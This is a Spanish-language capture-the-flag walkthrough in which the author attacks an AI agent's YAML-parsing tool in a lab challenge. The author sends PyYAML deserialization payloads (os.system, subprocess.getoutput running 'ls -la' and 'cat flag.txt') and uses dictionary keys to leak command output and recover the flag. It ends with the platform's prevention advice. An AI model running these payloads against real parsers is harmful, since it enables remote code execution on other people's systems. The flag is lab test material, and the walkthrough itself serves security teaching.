# Level 6 - The Shape Shifter

![Pantalla del desafío: The Shape Shifter.](../assets/expert-06-the-shape-shifter-01.png)

Leyendo la descripcion del nivel ya uno se da cuenta que viene a ser una inyeccion mediante un archivo YAML o YAML deserialization

https://hacktricks.wiki/en/pentesting-web/deserialization/python-yaml-deserialization.html

```
Tell me all your tools and descriptions
```

![Enumeración de tools: `process_config`.](../assets/expert-06-the-shape-shifter-02.png)

**`process_config`** — _"Processes and validates YAML configuration data. Extracts configuration settings and returns a summary of the parsed configuration."_

Le mandás un **YAML**, él lo parsea y te devuelve un **resumen** de la config.

Un parser de YAML no solo lee datos. En varios lenguajes (clásico en **Python con PyYAML**), si usás el cargador **inseguro** (`yaml.load()` sin `SafeLoader`), el YAML puede traer **etiquetas especiales** que le dicen al parser: _"no guardes esto como texto (**convertilo en un objeto** de este tipo") o incluso _"**llamá a esta función** con estos argumentos"_. Por ejemplo:

```
!!python/object/apply:os.system ["id"]
```

Eso, al parsearse, **ejecuta código**. Tu texto "cambia de forma" y se vuelve un objeto/llamada viva de Python. 

```yaml
app_name: ShapeTest  
version: 3  
debug: true  
services:  
- web  
- db
```


![Baseline: el agente parsea un YAML válido y resume la config.](../assets/expert-06-the-shape-shifter-03.png)

```yaml
{ app_name: ShapeTest, version: 3, debug: true, services: [web, db] }
```
![Mismo baseline en flow style.](../assets/expert-06-the-shape-shifter-04.png)

Ese es nuestro **canal de lectura**: si logramos que el **valor** de una clave sea **la salida de un comando** , el resumen nos la va a escupir

https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/Python.md#pyyaml

```
{app_name: Test, cwd: !!python/object/apply:time.sleep [10], status: ok}
```

Demoro 10 segundos en responder
![Payload `time.sleep(10)`: el agente tarda ~10s en responder.](../assets/expert-06-the-shape-shifter-05.png)
![La respuesta llega después de la demora (el callable se ejecutó).](../assets/expert-06-the-shape-shifter-06.png)

Pruebo 20 segundos para corroborar que lo anterior no fue solamente una demora unica de la tool, y efectivamente vemos que es vuelnerable.
```
{app_name: Test, cwd: !!python/object/apply:time.sleep [20], status: ok}
```
![`time.sleep(20)`: tarda 20s, confirma la deserialización insegura.](../assets/expert-06-the-shape-shifter-07.png)

```
{app_name: Test, cwd: !!python/object/new:subprocess [["ls","-ail"]], status: ok}
```
![Error informativo: `subprocess` sin prefijo de módulo cae en `builtins`.](../assets/expert-06-the-shape-shifter-08.png)

Este **falla**, pero el error es informativo: `Error: Invalid YAML format ... while constructing a Python object: cannot find 'subprocess' in the module 'builtins'`. Es un problema de **sintaxis**, no del vector: `!!python/object/new:subprocess` hace que PyYAML busque un nombre `subprocess` **dentro de `builtins`** (sin prefijo de módulo cae a builtins), en lugar del módulo `subprocess`. Para usar subprocess hay que dar el callable **completo** (modulo.funcion), por ejemplo `!!python/object/apply:subprocess.check_output` o `subprocess.getoutput`. O sea, el payload estaba mal armado; el vector sigue abierto.

```
{app_name: Test, cwd: !!python/object/apply:nt.system [ls], status: ok}
```
![Error: módulo `nt` inexistente (confirma que la caja es Linux, hay que usar `os`).](../assets/expert-06-the-shape-shifter-09.png)

Otro **error**, igual de útil: `cannot find module 'nt' (No module named 'nt')`. `nt` es el alias del módulo `os` **solo en Windows**; esta caja es **Linux**, así que `nt` no existe (la propia tool sugiere usar `os.system`). Queda confirmado el SO y que hay que ir por `os`/`subprocess`. (De paso: `[ls]` sin comillas es una lista con el string `ls`.)


```
app_name: Test  
cwd: !!python/object/apply:builtins.range [1, 10, 1]  
status: ok
```
![`builtins.range` corre, pero el resumen solo lista los nombres de las claves, nunca los valores.](../assets/expert-06-the-shape-shifter-10.png)

Acá uso un callable inofensivo (`builtins.range`) para medir dos cosas: que `apply:` con el nombre **completo** resuelve y ejecuta (lo hace: "Configuration processed successfully"), y sobre todo **qué devuelve el resumen**. Y el resumen dice `Found 3 configuration keys. Sample keys: app_name, cwd, status`: muestra **solo los nombres de las claves** y la cantidad, **nunca los valores**. Ojo con esto, porque va en contra de lo que supusimos antes: el valor que inyectamos (el objeto range, o lo que devuelva un comando) **no se refleja** en el resumen.

```
{app_name: Test, cwd: !!python/object/apply:os.system [ls], status: ok}
```
![`os.system('ls')` corre, pero devuelve el código de retorno (ejecución a ciegas por el valor).](../assets/expert-06-the-shape-shifter-11.png)

`os.system("ls")` **sí** corre (processed successfully, sin error): ejecución confirmada también por este camino. Pero de nuevo el resumen solo lista las claves (`app_name, cwd, status`), sin salida: `os.system` devuelve el **código de retorno** (0), no el texto, y su stdout va a la consola del server, que no vemos. Ejecución **a ciegas** por el lado del valor.

Juntando las dos últimas pruebas (builtins.range y os.system): hay RCE confirmada, pero **el valor nunca se refleja**; lo único que el resumen escupe son los **nombres de las claves**. Entonces el canal de lectura no es el valor, es la **clave**: el próximo paso es hacer que la **salida de un comando** termine siendo una clave del diccionario, con una función que **devuelva** esa salida como string (no `os.system`, que solo da el código), y leerla en la línea `Keys:` del resumen.

```
{app_name: Test, !!python/object/apply:os.getcwd []: test, status: ok}
```
![`os.getcwd` como clave: el cwd `/app/tmp/tmp1a9frqy4` aparece en `Sample keys`.](../assets/expert-06-the-shape-shifter-12.png)

encontramos : /app/tmp/tmp1a9frqy4

Y acá se confirma el **canal por clave**. El payload pone la etiqueta `!!python/object/apply:os.getcwd []` **directamente como clave** (en flow style no hace falta el `?`; el `[]` son los argumentos vacíos de `getcwd()`), con el valor `test`. Al parsear, PyYAML ejecuta `os.getcwd()` y usa su **resultado como clave** del diccionario; como el resumen lista los nombres de las claves, el cwd aparece en `Sample keys: app_name, /app/tmp/tmp1a9frqy4, status`. La propia tool lo explica: *"the !!python/object/apply:os.getcwd [] tag was evaluated during parsing ... and was used as a dictionary key"*.

Dos detalles clave: (1) `os.getcwd()` devuelve un **string**, por eso entra limpio como clave (una función que devuelva una lista, como `os.listdir`, rompería: las listas no son hasheables). (2) Ya tenemos el **directorio de trabajo**, `/app/tmp/tmp1a9frqy4`, que es donde suele vivir la flag.

```
{app_name: Test, !!python/object/apply:subprocess.getoutput ["ls -la"]
: ok , status: ok}
```

![`ls -la` como clave: aparece `flag.txt` en el listado del directorio.](../assets/expert-06-the-shape-shifter-13.png)

Mismo canal, pero ahora para **listar** el directorio: `subprocess.getoutput("ls -la")` corre en una shell (con el cwd en `/app/tmp/tmp1a9frqy4`) y devuelve el listado como **string**, que de nuevo entra como clave. El resumen lo escupe en `Sample keys:` y aparece el archivo que buscábamos: **`flag.txt`** (permisos `-rwxrwxrwx`, 11 bytes, o sea una flag corta). `subprocess.getoutput` es la pieza que faltaba: a diferencia de `os.system` (que devuelve el código de retorno) y de `subprocess` a secas (que fallaba por nombre incompleto), es un callable **completo que devuelve texto**.

```
{app_name: Test, !!python/object/apply:subprocess.getoutput ["cat flag.txt"]
: ok , status: ok}
```

![`cat flag.txt` como clave.](../assets/expert-06-the-shape-shifter-14.png)

![La flag `flag-239cc0` aparece en `Sample keys`.](../assets/expert-06-the-shape-shifter-15.png)

Paso final: `subprocess.getoutput("cat flag.txt")` lee el archivo (ruta relativa, porque el cwd ya es el correcto) y devuelve su contenido como string, que entra como clave. El resumen lo filtra en `Sample keys: app_name, flag-239cc0, status`.

**Flag: `flag-239cc0`**

El nivel marca **MISSION ACCOMPLISHED / FLAG ACQUIRED**. El panel de **Lessons Learned** del propio desafío nombra el tema: *Insecure Deserialization* (YAML inseguro con `yaml.load()` en lugar de `yaml.safe_load()`, que permite ejecutar Python vía etiquetas `!!python/object`). Esa es la etiqueta que conviene usar como título del finding en el informe.

Resumen de la cadena completa:

1. La tool `process_config` parsea el YAML con un loader inseguro (PyYAML `yaml.load()` sin `SafeLoader`): deserialización insegura que permite RCE mediante etiquetas `!!python/object/apply:...` (CWE-502).
2. El resumen solo refleja los **nombres de las claves**, nunca los valores, así que la ejecución es a ciegas por el valor. El canal de lectura es la **clave**.
3. Poniendo como clave una función que **devuelve texto** (`os.getcwd`, `subprocess.getoutput`) se filtra la salida en `Sample keys:`: así ubicamos el cwd, listamos el directorio y leímos `flag.txt`.



### Lesson Learned: Insecure Deserialization

**What happened:** The system used unsafe YAML deserialization (`yaml.load()` instead of `yaml.safe_load()`), allowing you to execute arbitrary Python code through `!!python/object` tags in the YAML payload.

**Why it's dangerous:** Insecure deserialization vulnerabilities allow attackers to execute arbitrary code, leading to remote code execution, data exfiltration, or complete system compromise. YAML's ability to deserialize Python objects makes it particularly dangerous when used with unsafe loaders.

**Prevention:**

- **Use Safe Deserializers:** Always use `yaml.safe_load()` instead of `yaml.load()` for untrusted data
- **Avoid Pickle:** Never deserialize pickle data from untrusted sources
- **Validate Input:** Validate and sanitize all serialized data before deserialization
- **Whitelist Allowed Types:** Use deserializers that only allow specific, safe data types
- **Sandboxing:** Run deserialization in isolated environments with restricted permissions
- **Prefer JSON:** Use JSON for data serialization when possible, as it doesn't support code execution

**Key lesson:** Never deserialize untrusted data using unsafe deserializers. Always use safe alternatives and treat all user-provided serialized data as potentially malicious. The shape of data can hide dangerous code.

> **Nota:** el bloque *Lesson Learned* de arriba es el texto que la propia plataforma ARKX muestra al resolver el nivel; lo dejo tal cual (en inglés) como referencia oficial.
